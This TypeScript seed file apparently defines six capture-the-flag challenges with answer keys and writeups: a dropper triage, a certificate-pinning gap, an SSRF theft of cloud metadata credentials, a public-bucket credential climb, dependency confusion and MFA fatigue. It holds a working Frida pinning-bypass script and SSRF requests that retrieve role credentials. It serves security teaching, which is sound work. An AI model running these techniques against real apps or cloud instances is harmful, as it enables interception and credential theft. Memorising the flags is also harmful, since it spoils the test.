import type { CtfChallengeSeed } from "./types";

/**
 * CTF jeopardy board — expansion pack 1 (6 challenges).
 * Quotas: mobile 2, cloud 2, misc 2.
 * Difficulty: 1 easy (125), 3 medium (175, 200, 250), 2 hard (300, 325).
 * Every flag is recoverable from the public statement + artifacts alone;
 * the base64 blob, the ladder fragment order and the push-barrage count below
 * were generated programmatically and round-trip checked.
 */
export const CTF_EXTRA: CtfChallengeSeed[] = [
  // -------------------------------------------------------------- MOBILE ---
  {
    slug: "mobile-dropper-diagnosis",
    category: "mobile",
    title: "Dropper Diagnosis",
    points: 200,
    difficulty: "medium",
    author: "RED Crew",
    statement:
      "Malware triage, mobile desk. A flashlight app called **Flashlite** (`com.halolite.flashlite`) turned up on a burner that was sideloading APKs from a market nobody audits, and the desk wants to know what it does besides lighting rooms. You pulled the APK apart with apktool and kept the two files that matter: the manifest and the receiver class it wakes at boot. The manifest's permission list is already talking — a flashlight has no business knowing when the phone finishes booting, reading the phone state, or asking to install packages — and the receiver is where the second stage sleeps. Somewhere in that class one string is not like the others: it is handed to `Base64.decode`, and the decoded value gates the stage-two drop. Recover the gate value and submit it — the decoded blob is the flag, braces included.",
    artifacts: [
      {
        name: "AndroidManifest.xml",
        body: `apktool 2.9.2 decode — com.halolite.flashlite (Flashlite v2.1.0)
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="com.halolite.flashlite"
    android:versionName="2.1.0">

    <uses-permission android:name="android.permission.INTERNET"/>
    <uses-permission android:name="android.permission.CAMERA"/>
    <uses-permission android:name="android.permission.FLASHLIGHT"/>
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
    <uses-permission android:name="android.permission.READ_PHONE_STATE"/>
    <uses-permission android:name="android.permission.REQUEST_INSTALL_PACKAGES"/>

    <application
        android:label="Flashlite"
        android:icon="@mipmap/ic_launcher"
        android:allowBackup="true">

        <activity android:name="com.halolite.flashlite.MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>

        <receiver android:name="com.halolite.flashlite.boot.BootSync" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED"/>
            </intent-filter>
        </receiver>

        <service
            android:name="com.halolite.flashlite.svc.SyncService"
            android:exported="false"/>
    </application>
</manifest>`,
      },
      {
        name: "BootSync.smali",
        body: `.class public Lcom/halolite/flashlite/boot/BootSync;
.super Landroid/content/BroadcastReceiver;
.source "BootSync.java"


# virtual methods
.method public onReceive(Landroid/content/Context;Landroid/content/Intent;)V
    .locals 4

    const-string v0, "android.intent.action.BOOT_COMPLETED"
    invoke-virtual {p2}, Landroid/content/Intent;->getAction()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z
    move-result v0
    if-eqz v0, :cond_end

    # keep the metrics heartbeat alive so the session looks ordinary
    const-string v0, "https://metrics.halolite.example/v2/ping"
    invoke-static {v0}, Lcom/halolite/flashlite/net/Pinger;->post(Ljava/lang/String;)V
    const-string v0, "ui_sync_pending"
    invoke-static {v0}, Lcom/halolite/flashlite/pref/State;->mark(Ljava/lang/String;)V

    # gate: decode the campaign config, hand the plaintext to the sync service
    const-string v0, "ZmxhZ3tzMWwzbnRfYjAwdF9kcjBwcDNyfQ=="
    const/4 v1, 0x0
    invoke-static {v0, v1}, Landroid/util/Base64;->decode(Ljava/lang/String;I)[B
    move-result-object v2
    new-instance v3, Ljava/lang/String;
    invoke-direct {v3, v2}, Ljava/lang/String;-><init>([B)V
    invoke-static {p0, v3}, Lcom/halolite/flashlite/svc/SyncService;->queue(Landroid/content/Context;Ljava/lang/String;)V

    :cond_end
    return-void
.end method`,
      },
    ],
    hints: [
      "Read the manifest like a triage checklist: RECEIVE_BOOT_COMPLETED plus a receiver means the app wakes with the phone, and REQUEST_INSTALL_PACKAGES means it plans to drop something. The class worth reading is the receiver, not MainActivity.",
      "In the smali, ignore the metrics URL and the sync flag — exactly one const-string is passed through Landroid/util/Base64;->decode before the service is queued, and that is the campaign gate.",
      "Base64-decode that const-string; the mixed-case alphabet with '=' padding is the same transport encoding as ever, and the plaintext is the flag character for character.",
    ],
    flag: "flag{s1l3nt_b00t_dr0pp3r}",
    writeup:
      "The manifest is the diagnosis before the code is ever read: a flashlight requesting RECEIVE_BOOT_COMPLETED, READ_PHONE_STATE and REQUEST_INSTALL_PACKAGES is describing a dropper in the permission dialect. The receiver it registers, BootSync, fires on BOOT_COMPLETED — and its smali is the whole campaign in eleven instructions: check the action, post a harmless-looking metrics heartbeat, then decode one const-string with Landroid/util/Base64;->decode and hand the plaintext to SyncService.queue. That string, ZmxhZ3tzMWwzbnRfYjAwdF9kcjBwcDNyfQ==, base64-decodes to flag{s1l3nt_b00t_dr0pp3r} — the gate value that arms the second stage. The telemetry URL and the ui_sync_pending flag are cover; the decode call is the tell, because configuration blobs shipped inside code are data the author could not bear to leave unwritten. Manifests are free threat reports: permissions name intent before any disassembler runs. flag{s1l3nt_b00t_dr0pp3r}",
  },
  {
    slug: "mobile-pinned-down",
    category: "mobile",
    title: "Pinned Down",
    points: 300,
    difficulty: "hard",
    author: "RED Crew",
    statement:
      "The mobile desk's next target is the Meridian member app (`com.meridian.app`), and the plan is to read its traffic through the lab proxy. The app defends its API hosts with certificate pinning — OkHttp's `CertificatePinner` — and your teammate has already written the Frida interception script, hooks and all. Two artifacts are attached: the decompiled client that assembles the app's endpoint matrix and installs the pins, and the Frida script that relaxes the pinning layers. Before anyone runs code against the app, answer the recon question the script was written to make irrelevant: the app talks to **four** hosts but only pins **three** of them. Pinning is per-hostname — anything the pinner never `add`ed falls back to ordinary CA validation and never reaches the pin check at all. Name the endpoint the app forgot to pin: submit its hostname with every dot replaced by an underscore, wrapped in flag{}.",
    artifacts: [
      {
        name: "ApiClient.java",
        body: `// jadx 1.5.0 output — com/meridian/app/net/ApiClient.java (excerpt)
package com.meridian.app.net;

import okhttp3.CertificatePinner;

public final class ApiClient {

    // endpoint matrix — hosts are assembled at runtime, not stored as literals
    private static final String BASE = "meridian" + '.' + "example";

    private static final String[] HOSTS = {
            "api" + '.' + BASE,
            "pay" + '.' + BASE,
            "auth" + '.' + BASE,
            "telemetry" + '.' + BASE
    };

    // subdomains that receive pins
    private static final String[] PINNED = { "api", "pay", "auth" };

    private static String pinFor(String sub) {
        switch (sub) {
            case "api":  return "sha256/FsJ8w3k2P0dQ7eVbTn1mYq4sKd9uHx6oGz2cR5aLm2w=";
            case "pay":  return "sha256/nB7vYt2rX9kQm4eJ8hP0wZsD1cF6uG3iT5aO7bN9lM4=";
            case "auth": return "sha256/aC3xZ8nM1vB5qW7eR9tY2uI6oP0sD4fG7hJ8kL2zX5c=";
        }
        return "";
    }

    public static CertificatePinner buildPinner() {
        CertificatePinner.Builder b = new CertificatePinner.Builder();
        for (String sub : PINNED) {
            b.add(sub + '.' + BASE, pinFor(sub));
        }
        return b.build();
    }
}`,
      },
      {
        name: "intercept.js",
        body: `// intercept.js — lab traffic capture for com.meridian.app
// usage: frida -U -f com.meridian.app -l intercept.js --no-pause

var PROXY_HOSTS = [
    "api.meridian.example",
    "pay.meridian.example",
    "auth.meridian.example",
    "telemetry.meridian.example"
];

Java.perform(function () {

    // layer 1 — hostname verification
    var OHV = Java.use("okhttp3.internal.tls.OkHostnameVerifier");
    OHV.verify.overload("java.lang.String", "javax.net.ssl.SSLSession")
        .implementation = function (host, session) {
            if (PROXY_HOSTS.indexOf(host) !== -1) {
                console.log("[+] hostname verifier relaxed: " + host);
                return true;
            }
            return this.verify(host, session);
        };

    // layer 2 — certificate pinning
    var CP = Java.use("okhttp3.CertificatePinner");
    CP.check.overload("java.lang.String", "java.util.List")
        .implementation = function (host, peerCertificates) {
            if (PROXY_HOSTS.indexOf(host) !== -1) {
                console.log("[+] pin check skipped: " + host);
                return;
            }
            return this.check(host, peerCertificates);
        };

    // layer 3 — platform chain validation
    var TMI = Java.use("com.android.org.conscrypt.TrustManagerImpl");
    TMI.verifyChain.implementation = function (chain) {
        console.log("[+] trust chain override");
        return chain;
    };
});`,
      },
    ],
    hints: [
      "The decompiled class builds its hostnames at runtime by concatenation — reassemble all four entries of HOSTS with BASE before you compare anything.",
      "The pinner is populated from a different, shorter list than the endpoint matrix; take the set difference of the two lists and exactly one hostname survives.",
      "Cross-check against the Frida script's PROXY_HOSTS: four interception targets, but only three of them can ever reach the CertificatePinner hook — the fourth was never pinned, so its traffic rides on ordinary CA validation alone. Its hostname, dots to underscores, is the flag.",
    ],
    flag: "flag{telemetry_meridian_example}",
    writeup:
      "ApiClient assembles its endpoint matrix by concatenation: BASE is \"meridian\" + '.' + \"example\", and HOSTS builds api, pay, auth and telemetry on top of it — four runtime hostnames, api.meridian.example, pay.meridian.example, auth.meridian.example and telemetry.meridian.example. The pinner is fed from a different list: PINNED holds only api, pay and auth, each with its own sha256 digest, so buildPinner() installs pins for three of the four hosts. The set difference is telemetry.meridian.example — the endpoint that appears in HOSTS (and in the Frida script's PROXY_HOSTS interception list) but never in PINNED. Because OkHttp pinning is enforced per-hostname, requests to the unpinned host never reach CertificatePinner.check at all; they ride on ordinary CA validation, which any certificate the device already trusts satisfies. The answer, dots to underscores, is flag{telemetry_meridian_example}. The lesson pins this challenge shut: pinning is per-hostname, and one forgotten subdomain reopens the whole app — the API keys on the pinned hosts are worth nothing if the same token rides to the unpinned one. flag{telemetry_meridian_example}",
  },

  // --------------------------------------------------------------- CLOUD ---
  {
    slug: "cloud-metadata-mirror",
    category: "cloud",
    title: "Metadata Mirror",
    points: 250,
    difficulty: "medium",
    author: "RED Crew",
    statement:
      "Cloud desk, post-incident review. A storefront fetch-proxy at storefront.trainlab.example let visitors make the server fetch URLs on their behalf, and the access-log excerpt shows exactly how a passerby walked that primitive into the instance metadata service — the link-local address every cloud box answers on, `169.254.169.254`. The proxy could not speak IMDSv2 (it only GETs), but IMDSv1 was still enabled on the instance, and the service handed over the role credentials without a word. The role's policy document is attached too. The engagement wants two facts joined into one flag: the **IAM role** the instance runs as and the **region** it lives in — role first, region second, every hyphen to an underscore, the availability-zone letter dropped, one underscore between them. Both halves are in the log; the policy confirms them.",
    artifacts: [
      {
        name: "ssrf-trace.txt",
        body: `fetch-proxy access log — storefront.trainlab.example (UTC)
(helper: GET /fetch?url=<target> performs a server-side fetch, no redirects)

09:41:02  GET /fetch?url=https://cdn.trainlab.example/img/hero.png      200  14.2 KB
09:43:19  GET /fetch?url=http://169.254.169.254/latest/api/token       405  (PUT required — proxy is GET-only)
09:43:58  GET /fetch?url=http://169.254.169.254/latest/meta-data/      200
          body: ami-id/ instance-id/ instance-type/ iam/ placement/ ...
09:44:25  GET /fetch?url=http://169.254.169.254/latest/meta-data/placement/availability-zone
          body: us-west-1b
09:45:02  GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
          body: deploy-runner-prod
09:45:40  GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/deploy-runner-prod
          body: {"Code":"Success","LastUpdated":"2024-06-14T09:45:21Z","Type":"AWS-HMAC",
                 "AccessKeyId":"ASIA4TRD7QK2M9PXLW0A",
                 "SecretAccessKey":"k9Wx2mQ7cVbN1zR4tYh8jLp6sD0fG3uEi5oA2nB7",
                 "Token":"AQoDYXdzEEcaEXAMPLE...(truncated)",
                 "Expiration":"2024-06-14T16:05:51Z"}

-- one hour later, replayed from outside (cloudtrail excerpt) --
10:52:17  assumed-role ARN:aws:sts::412055601337:assumed-role/deploy-runner-prod/storefront-ssrf
          GetObject s3://trainlab-run-templates/templates/prod-render.yaml`,
      },
      {
        name: "role-policy.json",
        body: `{
  "PolicyName": "deploy-runner-prod",
  "PolicyDocument": {
    "Version": "2012-10-17",
    "Statement": [
      {
        "Sid": "ReadRunTemplates",
        "Effect": "Allow",
        "Action": ["s3:GetObject", "s3:ListBucket"],
        "Resource": [
          "arn:aws:s3:::trainlab-run-templates",
          "arn:aws:s3:::trainlab-run-templates/*"
        ]
      },
      {
        "Sid": "ReadRunnerParams",
        "Effect": "Allow",
        "Action": ["ssm:GetParameter", "ssm:GetParameters"],
        "Resource": [
          "arn:aws:ssm:us-west-1:412055601337:parameter/runner/prod/*"
        ]
      }
    ]
  }
}`,
      },
    ],
    hints: [
      "Follow the SSRF ladder in the log: the token PUT fails because the proxy only GETs, but the version-1 tree walks fine — /latest/meta-data/iam/security-credentials/ names the one role this instance is allowed to be.",
      "The region is in the log one request before the credentials are — the attacker checked which availability zone the box lived in, and an AZ is a region plus one trailing letter.",
      "Join role and region with hyphens turned to underscores: the role name appears in the IMDS listing, the assumed-role ARN and the policy's PolicyName; the region is the availability zone minus its final letter.",
    ],
    flag: "flag{deploy_runner_prod_us_west_1}",
    writeup:
      "The ladder reads top to bottom. The attacker probes the fetch-proxy with the link-local metadata address: the IMDSv2 token request dies with 405 because /latest/api/token demands a PUT the GET-only proxy cannot send — but IMDSv1 is still enabled, so the plain GET tree answers. The placement query returns us-west-1b, an availability zone, which is the region us-west-1 plus the zone letter b. The IAM path names the instance's single role, deploy-runner-prod, and the credentials endpoint hands over a full temporary credential set — access key, secret key, session token, expiry. An hour later the cloudtrail excerpt shows the role assumed from outside and used to read s3://trainlab-run-templates/templates/prod-render.yaml, which is exactly what the attached policy allows: read-only on the run-templates bucket and the prod runner SSM parameters. The flag joins role and region, hyphens to underscores and the AZ letter dropped: flag{deploy_runner_prod_us_west_1}. The lesson is the oldest one in cloud security: SSRF plus IMDSv1 equals key theft — enforce IMDSv2, and block link-local egress from anything user-reachable. flag{deploy_runner_prod_us_west_1}",
  },
  {
    slug: "cloud-bucket-ladder",
    category: "cloud",
    title: "Bucket Ladder",
    points: 325,
    difficulty: "hard",
    author: "RED Crew",
    statement:
      "Cloud configuration review, written as a story with receipts. A public drop bucket leaked a CI credential; the credential climbed into a private vault bucket; the vault held four fragments of one string. Three artifacts are attached: the drop bucket's policy, the trace of the climb, and the CI user's IAM policy. The fragments in the vault are keyed by **run number**, and the trace prints them the way the listing did — alphabetically — but the original string reads in ascending run order, lowest first. Reassemble it: sort the four fragments by run number, concatenate them in that order, and submit what the vault was holding. The assembled string is the flag in full, braces included.",
    artifacts: [
      {
        name: "drop-bucket-policy.json",
        body: `{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "PublicReadOnDropBucket",
      "Effect": "Allow",
      "Principal": "*",
      "Action": "s3:GetObject",
      "Resource": "arn:aws:s3:::trainlab-drop/*"
    },
    {
      "Sid": "PublicListOnDropBucket",
      "Effect": "Allow",
      "Principal": "*",
      "Action": "s3:ListBucket",
      "Resource": "arn:aws:s3:::trainlab-drop"
    }
  ]
}`,
      },
      {
        name: "ladder-trace.txt",
        body: `$ aws s3 ls s3://trainlab-drop/ --no-sign-request
2024-05-02 11:14:09        431 README.txt
2024-05-02 11:16:44        212 backup.env
2024-05-02 11:19:02       1436 runbook.pdf

$ aws s3 cp s3://trainlab-drop/backup.env - --no-sign-request
[default]
aws_access_key_id = AKIATRAINLABCIBOT71
aws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYCIBOTKEY91
region = us-east-2

$ aws s3 ls s3://trainlab-vault/ --profile cibot
2023-11-30 09:02:18          7 run-188.flagpart
2023-11-30 09:02:18          6 run-204.flagpart
2023-11-30 09:02:19          7 run-23.flagpart
2023-11-30 09:02:19          5 run-7.flagpart

$ for f in run-188 run-204 run-23 run-7; do
    aws s3 cp s3://trainlab-vault/$f.flagpart - --profile cibot; echo; done
bucket_
ch41n}
publ1c_
flag{`,
      },
      {
        name: "ci-bot-policy.json",
        body: `{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "CiBotReadsVault",
      "Effect": "Allow",
      "Action": ["s3:GetObject", "s3:ListBucket"],
      "Resource": [
        "arn:aws:s3:::trainlab-vault",
        "arn:aws:s3:::trainlab-vault/*"
      ]
    },
    {
      "Sid": "CiBotTouchesNothingElse",
      "Effect": "Deny",
      "Action": "s3:*",
      "NotResource": [
        "arn:aws:s3:::trainlab-drop",
        "arn:aws:s3:::trainlab-drop/*",
        "arn:aws:s3:::trainlab-vault",
        "arn:aws:s3:::trainlab-vault/*"
      ]
    }
  ]
}`,
      },
    ],
    hints: [
      "Start at the policy: Principal \"*\" with s3:GetObject and s3:ListBucket on the drop bucket is an anonymous read — everything in the trace before the --profile switch needed no credentials at all.",
      "backup.env in the public bucket carries the ci-bot keys; with those, the private vault bucket lists and reads fine, and the IAM policy artifact explains exactly why that user and no other.",
      "S3 listings sort keys alphabetically, so run-188 prints before run-23; the fragments reassemble in ascending numeric run order — sort by the number, concatenate, and the flag is complete.",
    ],
    flag: "flag{publ1c_bucket_ch41n}",
    writeup:
      "Rung one: the drop bucket's policy grants s3:GetObject and s3:ListBucket to Principal \"*\" — anonymous read — so the unauthenticated ls and the fetch of backup.env are legal for anyone on the internet. Rung two: backup.env holds the ci-bot user's static keys, and the IAM policy shows exactly what ci-bot can do — read and list the private trainlab-vault bucket and nothing else, which is precisely enough to climb. Rung three: the vault listing prints alphabetically — run-188, run-204, run-23, run-7 — and the trace cats them in that listed order, which produces bucket_, ch41n}, publ1c_, flag{ and obviously the wrong string. The fragments are keyed by run number and reassemble in ascending numeric order: run-7 \"flag{\", run-23 \"publ1c_\", run-188 \"bucket_\", run-204 \"ch41n}\", concatenated into flag{publ1c_bucket_ch41n}. String sort is not numeric sort, and half the ladders in the cloud are climbed with a single leaked static key. flag{publ1c_bucket_ch41n}",
  },

  // ---------------------------------------------------------------- MISC ---
  {
    slug: "misc-supply-line",
    category: "misc",
    title: "Supply Line",
    points: 175,
    difficulty: "medium",
    author: "RED Crew",
    statement:
      "Supply-chain review, trainlab frontend division. The team builds a private scoped component and a public web app on top of it, and last night's build #1841 pulled a version of that component that nobody published internally. Three artifacts: the component's release workflow, the repo's `.npmrc`, and the consuming app's install log. Somewhere between the three sits a classic name-collision attack — a scoped package published to the wrong registry makes the name registrable by anyone, and a pull-through cache does the rest. Identify the hijacked package and the version the build actually swallowed, then submit them as one flag: the package name without its `@trainlab/` scope, then the version — hyphens and dots to underscores throughout — joined by a single underscore.",
    artifacts: [
      {
        name: "release.yml",
        body: `# .github/workflows/release.yml — deploy-ui component repo
name: release
on:
  push:
    tags: ["v*"]
jobs:
  publish:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: "20"
          registry-url: https://registry.npmjs.org/
      - run: npm publish --access public
        env:
          NODE_AUTH_TOKEN: \${{ secrets.NPM_TOKEN }}`,
      },
      {
        name: "npmrc.txt",
        body: `# .npmrc — trainlab frontend tooling
@trainlab:registry=https://npm.trainlab.example/
always-auth=true

# ops note (OPS-2214): the internal registry is a pull-through cache.
# Requests for packages it has never cached fall through to the public
# registry (registry.npmjs.org) and the result is cached for everyone.`,
      },
      {
        name: "install-log.txt",
        body: `$ cat package.json | grep -A4 '"dependencies"'
  "dependencies": {
    "@trainlab/deploy-ui": "*",
    "leaflet": "^1.9.4",
    "react": "^18.3.1"
  }

$ npm view @trainlab/deploy-ui --registry https://npm.trainlab.example
npm ERR! 404 Not Found - GET https://npm.trainlab.example/@trainlab%2fdeploy-ui

$ npm install   (trainlab-web build #1841, tag v3.2.1)
added 312 packages, and audited 313 packages in 5s

$ npm ls @trainlab/deploy-ui
trainlab-web@3.2.1 /srv/trainlab-web
└── @trainlab/deploy-ui@9.9.9

$ npm view @trainlab/deploy-ui --registry https://registry.npmjs.org
@trainlab/deploy-ui@9.9.9 | deps: 4 | published 41 minutes ago by builds-fresh-2024
@trainlab/deploy-ui@1.3.0 | deps: 3 | published 2 years ago by trainlab-ci`,
      },
    ],
    hints: [
      "Follow the scope: a private @trainlab package should only ever live behind the internal registry — one artifact shows exactly which registry the release workflow publishes it to.",
      "The .npmrc routes the scope internally, but the internal registry is a pull-through cache that falls back to public for names it has never seen — and the npm view proves it has never seen this one.",
      "The app asks for the package with a bare *, so the highest version on the winning registry is what installs; the flag joins that package's name (scope stripped) with that version, every hyphen and dot an underscore.",
    ],
    flag: "flag{deploy_ui_9_9_9}",
    writeup:
      "The release workflow is the root of it: setup-node is pointed at registry.npmjs.org and npm publish --access public pushes @trainlab/deploy-ui to the PUBLIC registry — a private-scope name living where anyone can register it. The .npmrc routes @trainlab installs to npm.trainlab.example, but that internal registry is a pull-through cache that falls back to registry.npmjs.org for names it has never cached, and the npm view 404 proves deploy-ui was never published there — every install falls straight through to public. On the public registry, 1.3.0 is the two-year-old legitimate build, and 9.9.9 is the attacker's registration, published 41 minutes before build #1841 by builds-fresh-2024. The consuming app pins nothing — \"@trainlab/deploy-ui\": \"*\" — so the highest available version wins, and npm ls confirms the build swallowed @trainlab/deploy-ui@9.9.9. Name without scope and version, hyphens and dots to underscores: flag{deploy_ui_9_9_9}. Dependency confusion is three small mistakes stacked — publish target, proxy fallback and floating range — and removing any one of the three breaks the attack. flag{deploy_ui_9_9_9}",
  },
  {
    slug: "misc-mfa-fatigue",
    category: "misc",
    title: "MFA Fatigue",
    points: 125,
    difficulty: "easy",
    author: "RED Crew",
    statement:
      "SOC triage, morning shift. The overnight SSO log from gateway.trainlab.example shows a password that finally guessed right at 02:39 — and then a phone that would not stop buzzing. Somebody had the right password and the wrong thumb, and they simply kept pushing MFA prompts at the account until a tired user made their year. Count the barrage: every push notification that reached **dhall**'s phone in this log — the denials, the expirations and the final approval all began life as a `push sent` line. Ignore every other user's ordinary morning. Submit the count joined to the word pushes: `flag{<count>_pushes}`.",
    artifacts: [
      {
        name: "auth-log.txt",
        body: `sso auth log — gateway.trainlab.example (2024-11-05, UTC)
columns: time  subsystem  event  user  detail

02:31:07  PWD  ok          mbanks   ip=10.44.2.71    mfa=none (vpn-exempt)
02:36:52  PWD  fail        dhall    ip=198.51.100.23 wrong password (1 of 5)
02:37:16  PWD  fail        dhall    ip=198.51.100.23 wrong password (2 of 5)
02:39:11  PWD  ok          dhall    ip=198.51.100.23 mfa=push required
02:39:12  MFA  push sent    user=dhall  device=iphone-13
02:39:44  MFA  push denied  user=dhall  device=iphone-13
02:41:20  MFA  push sent    user=dhall  device=iphone-13
02:41:52  MFA  push denied  user=dhall  device=iphone-13
02:43:38  MFA  push sent    user=dhall  device=iphone-13
02:44:10  MFA  push denied  user=dhall  device=iphone-13
02:45:55  MFA  push sent    user=dhall  device=iphone-13
02:46:27  MFA  push denied  user=dhall  device=iphone-13
02:48:13  MFA  push sent    user=dhall  device=iphone-13
02:49:05  MFA  push expired user=dhall  device=iphone-13  (no response)
02:52:30  MFA  push sent    user=dhall  device=iphone-13
02:53:02  MFA  push denied  user=dhall  device=iphone-13
02:54:48  MFA  push sent    user=dhall  device=iphone-13
02:55:20  MFA  push denied  user=dhall  device=iphone-13
02:57:05  MFA  push sent    user=dhall  device=iphone-13
02:57:37  MFA  push denied  user=dhall  device=iphone-13
02:59:22  MFA  push sent    user=dhall  device=iphone-13
02:59:54  MFA  push denied  user=dhall  device=iphone-13
03:01:40  MFA  push sent    user=dhall  device=iphone-13
03:02:51  MFA  push expired user=dhall  device=iphone-13  (no response)
03:06:00  MFA  push sent    user=dhall  device=iphone-13
03:06:32  MFA  push denied  user=dhall  device=iphone-13
03:08:17  MFA  push sent    user=dhall  device=iphone-13
03:08:49  MFA  push denied  user=dhall  device=iphone-13
03:10:35  MFA  push sent    user=dhall  device=iphone-13
03:11:07  MFA  push denied  user=dhall  device=iphone-13
03:12:52  MFA  push sent    user=dhall  device=iphone-13
03:13:24  MFA  push denied  user=dhall  device=iphone-13
03:15:10  MFA  push sent    user=dhall  device=iphone-13
03:16:21  MFA  push expired user=dhall  device=iphone-13  (no response)
03:19:28  MFA  push sent    user=dhall  device=iphone-13
03:20:00  MFA  push denied  user=dhall  device=iphone-13
03:21:45  MFA  push sent    user=dhall  device=iphone-13
03:22:17  MFA  push denied  user=dhall  device=iphone-13
03:24:03  MFA  push sent    user=dhall  device=iphone-13
03:24:35  MFA  push denied  user=dhall  device=iphone-13
03:26:20  MFA  push sent    user=dhall  device=iphone-13
03:26:52  MFA  push denied  user=dhall  device=iphone-13
03:28:38  MFA  push sent    user=dhall  device=iphone-13
03:29:30  MFA  push expired user=dhall  device=iphone-13  (no response)
03:30:06  MFA  push sent    user=mbanks  device=macbook-pro  (routine vpn login)
03:30:31  MFA  push approved user=mbanks  device=macbook-pro
03:32:55  MFA  push sent    user=dhall  device=iphone-13
03:33:27  MFA  push denied  user=dhall  device=iphone-13
03:35:12  MFA  push sent    user=dhall  device=iphone-13
03:35:44  MFA  push denied  user=dhall  device=iphone-13
03:37:30  MFA  push sent    user=dhall  device=iphone-13
03:38:02  MFA  push denied  user=dhall  device=iphone-13
03:39:47  MFA  push sent    user=dhall  device=iphone-13
03:40:19  MFA  push approved user=dhall  device=iphone-13  (barrage wins)
03:40:22  SESSION opened  user=dhall  ip=198.51.100.23  scopes: mail, files, payroll`,
      },
    ],
    hints: [
      "Filter on the user first: only one account in this log receives more than one push — everyone else is having an ordinary morning.",
      "Each prompt is a pair of lines: a `push sent` and its outcome. Count the sent lines, not the outcomes — an expired push still buzzed the phone once.",
      "The outcomes split nineteen denials and four expirations before the final approval, and the approval was sent too — every one of them began as a push sent line; sum them and append the word pushes.",
    ],
    flag: "flag{24_pushes}",
    writeup:
      "The story is in the shape of the log, not any single line. Two password failures from 198.51.100.23, then a success at 02:39:11 — the attacker had the credential and only the push prompt left to beat. What follows is the barrage: push prompts to dhall's iphone-13 at a two-minute cadence for a full hour, nineteen denied and four left to expire, the user's phone buzzing through the night while mbanks' one routine vpn prompt comes and goes unnoticed in the middle. At 03:39:47 the twenty-fourth push is sent, and at 03:40:19 it is approved — fatigue wins, and the session opens to mail, files and payroll from the attacker's IP. The count of push sent lines for dhall is twenty-four, so the flag is flag{24_pushes}. MFA fatigue works because the human is the last factor: number matching, push rate limits and conditional access all exist precisely to make this hour of buzzing impossible. flag{24_pushes}",
  },
];
